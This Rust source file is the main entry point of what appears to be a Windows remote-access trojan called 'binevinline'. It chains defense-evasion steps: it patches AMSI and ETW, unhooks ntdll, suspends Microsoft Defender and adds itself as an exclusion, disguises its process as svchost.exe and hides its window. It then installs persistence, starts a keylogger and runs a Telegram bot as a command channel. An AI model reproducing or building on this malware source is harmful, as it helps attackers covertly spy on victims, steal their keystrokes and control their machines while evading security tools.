#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

fn main() {
    // mutex single-instance — OpenMutexW checks if another instance created it
    // avoids GetLastError which returns Result<(), Error> in 0.52
    unsafe {
        use windows::Win32::System::Threading::{OpenMutexW, CreateMutexW};
        use windows::core::w;
        const SYNCHRONIZE: u32 = 0x00100000;

        // try to open existing mutex — if Ok, another instance is running
        if OpenMutexW(SYNCHRONIZE, false, w!("Global\\binevinline-mutex")).is_ok() {
            return;
        }
        // first instance — create and hold mutex for process lifetime
        if let Ok(h) = CreateMutexW(None, true, w!("Global\\binevinline-mutex")) {
            std::mem::forget(h);
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence();

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
